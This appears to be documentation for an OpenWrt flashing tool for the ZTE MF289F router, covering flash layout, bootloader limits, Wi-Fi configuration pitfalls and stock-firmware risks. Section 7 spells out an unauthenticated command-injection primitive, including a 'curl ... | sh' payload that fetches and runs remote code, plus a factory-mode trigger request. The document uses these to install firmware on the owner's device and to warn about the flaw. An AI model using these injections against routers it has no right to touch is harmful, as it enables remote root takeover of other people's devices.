# 04: Pitfalls, Root Causes & Lessons Learned

This document summarizes the main traps encountered or prevented during live testing on Vodafone DE ZTE MF289F Ver.A(T2) running "CR_VDFDEMF289FV1.0.0B08", with root causes and protections.

## 1. Inverted MTD numbering vs. ZTE MF286D

- Trap: many public ZTE IPQ4019 guides target the MF286D, where SPI-NAND is mtd0 to mtd11 with mtd9 as rootfs, and SPI-NOR is mtd12 to mtd19.
- Reality on MF289F: SPI-NOR is mtd0 to mtd7 and SPI-NAND is mtd8 to mtd19. Here mtd9 holds 0:ART, the irreplaceable Wi-Fi calibration data, and mtd17 holds rootfs.
- The captured DE B08 stock table and OpenWrt 24.10.8 both use `0:reserved1` for mtd7. The flasher also accepts `reserved1` at this index for compatibility. Stock uses `0:ART` for mtd9 and OpenWrt uses `ART`. Versions 1.0.0 through 1.0.2 of the flasher rejected the OpenWrt mtd7 label during Stage 2 inspection ([issue #2](https://github.com/synistr/zte-mf289f-openwrt/issues/2)). If the router is already running OpenWrt initramfs, repeat the Step 4 inspection with a corrected build. There is no need to repeat Stage 1.
- Protection: enforce explicit checks that mtd9 is "0:ART" on stock or "ART" on OpenWrt, and that mtd17 is "rootfs" with size 0x01d00000, before any flash write.

## 2. OpenWrt 25.12.x vs. 24.10.8 differences

- Context: earlier OpenWrt 25.12.x releases on ipq40xx had upstream ath10k_ahb crash reports in GitHub issues #22793 and #27032. OpenWrt 25.12 also switches from opkg to apk and moves Wi-Fi `disabled='1'` from wifi-device to wifi-iface.
- Current status: OpenWrt 25.12.6 is live-tested on MF289F Ver.A(T2) and is the current default in mf289f-flasher, while OpenWrt 24.10.8 on Linux 6.6.144 remains supported as a conservative fallback.
- ASU package-list trap: `diff_packages=true` makes the submitted list absolute. Supplying only add-on packages in that mode removes profile defaults, including the network, SSH, and Wi-Fi stack, while still producing a structurally valid and correctly checksummed image. That caused the 25.12 image in issue #2 to contain a 2.75 MiB root instead of the roughly 4.85 MiB official root.
- Protection: mf289f-flasher verifies OpenWrt's `profiles.json` checksum, requests curated additions with `diff_packages=false`, and treats the manifest's release-native defaults and device packages as mandatory output. After download it opens SquashFS and refuses images missing any manifest/requested package metadata or critical boot/network/upgrade files. Removal-style custom package tokens are rejected.

## 3. Why direct single-stage flashing from stock Linux 3.14.77 fails

- Trap: trying to pivot_root into tmpfs from stock Linux 3.14.77, unmount /mnt, remove ubi_rootfs, and flash final OpenWrt kernel and rootfs in one pass.
- Live result: pivot_root and a clean non-lazy `umount /mnt` succeeded, but stock kernel 3.14.77's gluebi driver kept an exclusive reference on ubi_rootfs, causing `ubirmvol /dev/ubi0 -N ubi_rootfs` to fail with error 16, "Device or resource busy". The failed removal stopped the procedure before any flash write.
- Why ubi_rootfs cannot simply be overwritten in place: OpenWrt's ipq40xx DTS sets `root=/dev/ubiblock0_1` and its kernel ubiblock auto-attach code expects volume 1 to be named "rootfs", not "ubi_rootfs".
- Stock `/sbin/upgraded` quirk: stock `/sbin/upgraded` does not register its child process with `uloop_process_add`, so a helper exiting without calling `reboot -f` can stall until watchdog timeout.
- Boot OpenWrt initramfs in Stage 1 to release the gluebi lock. On [24.10.8](https://github.com/openwrt/openwrt/blob/v24.10.8/target/linux/ipq40xx/base-files/lib/upgrade/platform.sh#L26-L54) and [25.12.6](https://github.com/openwrt/openwrt/blob/v25.12.6/target/linux/ipq40xx/base-files/lib/upgrade/platform.sh#L27-L55), even a test run of sysupgrade rejects a layout containing `ubi_rootfs` or `ubi_rootfs_data`. [Stage 2](02-openwrt-installation.md#5-stage-2-permanent-openwrt-flash-over-lan-ethernet) checks the image and space before removing only the expected `ubi_rootfs`. It then tests the clean install with `sysupgrade -T -n`. A failed test stops installation. Never force it with `-F`.

## 4. DE B08 U-Boot 2012.07 FIT limits and ramdisk-1 stack overwrite

Disassembling mtd06.bin, which holds U-Boot 2012.07 build "jenkins-Soft4_MF289F1_VDFDE_CPE-115", and testing live revealed five bootloader facts:

1. No sha256 FIT hash support: `fit_image_check_hashes()` only accepts crc32, sha1, and md5. Any FIT containing a sha256 hash node fails to boot. Official OpenWrt images use crc32 and sha1 only, with configuration `config@ap.dk04.1-c1` and load and entry address 0x80208000. The flasher recalculates and compares the embedded FIT digest values; checking algorithm names alone does not detect a corrupt payload.
2. Stock boot-format check: `do_boot_signedimg()` expects a 40-byte (0x28) Qualcomm MBN header for `bootm 0x84000028` and panics if `scm_call(1, 19, ...)` fails. The verified DE B08 stock ubi0_0 instead starts with raw FIT magic 0xd00dfeed. That establishes the expected Stage 1 format but does not, by itself, prove the SoC Secure Boot fuse or enforcement state.
3. No `CONFIG_KEXEC`: stock Linux 3.14.77 has `# CONFIG_KEXEC is not set`, ruling out direct kexec from stock Linux.
4. Destructive `lr` auto-TFTP macro: if ubi0_0 kernel is missing, U-Boot runs `serverip=192.0.0.1; run lr`, which erases and overwrites mtd16 web and mtd17 rootfs. Never delete kernel to trigger `lr`.
5. U-Boot 2012.07 overwrites small appended FIT ramdisk-1 blobs:
   - When we appended a ~3.5 KiB CPIO ramdisk-1 overlay with `load = 0x86000000` to initramfs-zImage.itb to pre-enable Wi-Fi in Stage 1, `boot_ramdisk_high()` relocated the tiny ramdisk just below `sp - 1024`, near 0x8706e000.
   - The subsequent call to `ft_board_setup()`, which calls `ipq_fdt_fixup_socinfo` to write SMEM strings, grew U-Boot's stack downward into the tail bytes of the relocated ramdisk, truncating the first-boot script around line 38 so Wi-Fi did not start.
   - Protection: never append a FIT ramdisk-1 overlay on DE B08 U-Boot 2012.07. Both `mf289f-flasher verify-initramfs` and [scripts/verify_initramfs.sh](../scripts/verify_initramfs.sh) strictly reject any FIT image containing an external ramdisk-1 node. Use the unmodified official initramfs-zImage.itb over Ethernet LAN at 192.168.1.1, or compile a Buildroot initramfs with the files baked directly into the kernel's embedded initramfs via [scripts/prepare_initramfs_wifi_files.sh](../scripts/prepare_initramfs_wifi_files.sh) and [.github/workflows/build-wifi-initramfs.yml](../.github/workflows/build-wifi-initramfs.yml). Permanent sysupgrade images use SquashFS in ubi0_1 and are unaffected.

## 5. First-boot Wi-Fi race condition and 24.10 vs. 25.12 UCI schema

- Trap: putting a plain `uci set wireless.radio0.disabled=0` line in `/etc/uci-defaults/99-custom`.
- Root cause:
  1. On ipq40xx, ath10k radios often probe asynchronously via `/etc/hotplug.d/ieee80211/10-wifi-detect` after uci-defaults has finished, leaving new wireless sections disabled.
  2. OpenWrt 24.10 disables radios on wifi-device via `wireless.radio0.disabled='1'`, whereas 25.12 moves it to wifi-iface via `wireless.default_radio0.disabled='1'`.
- Protection: [templates/99-asu-defaults.sh](../templates/99-asu-defaults.sh) serializes execution with `/var/lock/mf289f-wifi.lock`, enables both wifi-device and wifi-iface, runs from uci-defaults, hotplug 20-mf289f-wifi-defaults, and `/etc/rc.local`, and only modifies untouched OpenWrt defaults where `ssid == 'OpenWrt'` and `disabled == '1'`.

## 6. Everyday hardware and network notes

| Symptom | Cause | Fix |
|---|---|---|
| Wi-Fi LED is off after flashing OpenWrt | OpenWrt binds the Wi-Fi LED to the phy0tpt traffic trigger; idle means LED off while Power and Network stay solid | Scan for Wi-Fi or connect via LAN; do not unplug power |
| 192.168.1.1 unreachable over Ethernet in initramfs | Cable is plugged into the WAN port instead of the LAN port | Move the Ethernet cable to the other port on the back of the router |
| Older 2.4 GHz devices fail to associate | WPA3/SAE or 802.11w PMF enabled on 2.4 GHz | Use WPA2-PSK with 802.11w PMF set to Disabled |
| Slow 2.4 GHz Wi-Fi with many SSIDs | Hardware supports up to 16 SSIDs per radio, but each sends 1 Mbps beacons every ~100 ms | Keep to 3 or 4 SSIDs per radio |
| QMI LTE stays dead after disconnect; Watchcat "Restart Interface" does not recover it | qmi.sh disables `--autoconnect` on Dual-Stack and `restart_iface` only toggles wwan0 link state | Use Watchcat `run_script` mode with [templates/lte-reconnect.sh](../templates/lte-reconnect.sh) plus fallback `ping_reboot` |
| LTE throughput capped around ~100 Mbps despite strong 4CA signal | xhci-hcd:usb1, both ath10k_ahb IRQs, and wwan0 RPS all default to CPU0 with Flow Offloading off | Enable `flow_offloading=1`, `packet_steering=2`, and [templates/mf289f-tune-irq.sh](../templates/mf289f-tune-irq.sh), verified up to ~369 Mbps |
| Stock firmware LAN exposure (`CHANGE_MODE` and `fac_mode=1`) | Stock MF289F firmware exposes unauthenticated factory daemons when `fac_mode="1"` is active, and any LAN client can also switch `fac_mode` from `"0"` to `"1"` on demand via the unauthenticated `CHANGE_MODE` web API without rebooting | Keep stock MF289F units isolated on a trusted LAN until migrated to OpenWrt |

## 7. Stock chkSvr command injection is both the entry point and a LAN risk

- Root cause on live DE B08: the unauthenticated 0xd1 handler builds `dd if=/dev/mtd6 of=/var/dump.bin bs=<user-input> count=1` with an 80-byte buffer and passes it to `system()`. Shell metacharacters are not filtered. The invalid `bs=x` prefix makes dd fail before opening flash, and `;` then executes the injected command.
- Confirmed primitive: `x;sleep 3;#` produced the live timing proof, and `x;id|curl ...;#` returned "uid=0(admin) gid=0(admin)". The flasher uses this primitive via `x;curl <pc>:<port>|sh;#` to run temporary root commands without installing anything persistently.
- Factory-mode trigger (confirmed in Vodafone IT B01 and Vodafone DE B08): if `fac_mode="0"` and TCP 3535 is closed, the stock web API still accepts `goformId=CHANGE_MODE&change_mode=1&AD=<AD>` using an `AD` token computed solely from public `wa_inner_version`, `cr_version`, and `RD` values. On the MF289F this invokes `mode_change 1` and starts `chkSvr` inside the running stock OS without rebooting.
- Tool-side protections: read `cr_version` through read-only `0xe6` first, select exact profiles for supported builds, warn on unknown builds, keep all device-profile, MTD, UBI, and stock-FIT checks enforced before any flash write, validate the 2049-byte request and 1025-byte response, cap the command to the 80-byte handler buffer, use a random result token, stream binary output with hashes and an exit-status trailer, and close every temporary listener afterward.
- Defensive consequence: any untrusted client on the stock LAN can enable factory mode even from `fac_mode="0"` and reach the same unauthenticated service. Keep stock routers on a trusted, isolated LAN. OpenWrt removes both the stock web API and the factory daemons completely.
